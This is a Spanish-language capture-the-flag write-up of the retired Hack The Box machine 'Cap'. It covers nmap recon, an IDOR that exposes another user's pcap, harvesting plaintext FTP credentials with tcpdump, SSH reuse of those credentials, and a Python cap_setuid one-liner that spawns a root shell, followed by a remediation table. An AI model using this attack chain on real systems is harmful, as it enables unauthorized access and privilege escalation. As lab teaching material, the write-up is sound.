# Hack The Box — Cap

| | |
|---|---|
| Plataforma | Hack The Box, Machines (retirada) |
| Sistema | Linux (Ubuntu) |
| Dificultad | Easy |
| Fecha | 04/11/2026 |
| Herramientas | nmap, Firefox, tcpdump / Wireshark, ssh, getcap |

## Resumen

Un **IDOR** en el panel web permite descargar una captura de red ajena con **credenciales FTP en texto plano**. Esas credenciales también valen para **SSH** y, una vez dentro, `python3.8` tiene la capability **cap_setuid**, que permite convertirse en root.

## 1. Reconocimiento

```bash
nmap -sC -sV -oN cap_nmap.txt <IP_OBJETIVO>
```

```
21/tcp open  ftp   vsftpd 3.0.3
22/tcp open  ssh   OpenSSH 8.2p1 Ubuntu
80/tcp open  http  Gunicorn (Security Dashboard)
```

## 2. Enumeración web: IDOR

El panel "Security Dashboard" sirve capturas de red en `/data/<número>`. La aplicación no comprueba de quién es cada captura, así que cambiando el número a `0` se descarga una que no es nuestra:

```
http://<IP_OBJETIVO>/data/0   →   0.pcap
```

## 3. Credenciales en la captura

El FTP no cifra, así que el usuario y la contraseña viajan en claro:

```bash
tcpdump -r 0.pcap -A | grep -iE 'USER|PASS'
```

```
USER nathan
PASS <contraseña en claro>
```

(También se ve en Wireshark con el filtro `ftp`.)

## 4. Acceso inicial

Las personas reutilizan contraseñas, así que se prueban en SSH:

```bash
ssh nathan@<IP_OBJETIVO>
```

```bash
cat user.txt
```

Flag de usuario obtenida (oculta).

## 5. Escalada a root

Se buscan binarios con capabilities especiales:

```bash
getcap -r / 2>/dev/null
```

```
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

`cap_setuid` deja a Python cambiar su UID a 0 (root):

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

```
root@cap:~# id
uid=0(root) gid=1001(nathan) groups=1001(nathan)
```

Flag de root obtenida (oculta).

## Vulnerabilidades y remediación

| Severidad | Vulnerabilidad | Remediación |
|---|---|---|
| Alta | IDOR en `/data/<id>` | Validar en el servidor que el recurso pertenece al usuario |
| Alta | Credenciales FTP en texto plano | Usar SFTP/FTPS |
| Media | Reutilización de contraseña (FTP = SSH) | Contraseñas distintas; SSH con clave |
| Crítica | `cap_setuid` en Python | `setcap -r /usr/bin/python3.8` |

## Lo que aprendí

- **IDOR**: si una URL lleva un identificador, prueba a cambiarlo.
- Un `.pcap` puede contener credenciales si el protocolo no cifra.
- Las **Linux capabilities** son una vía de escalada a revisar siempre (`getcap -r /`).
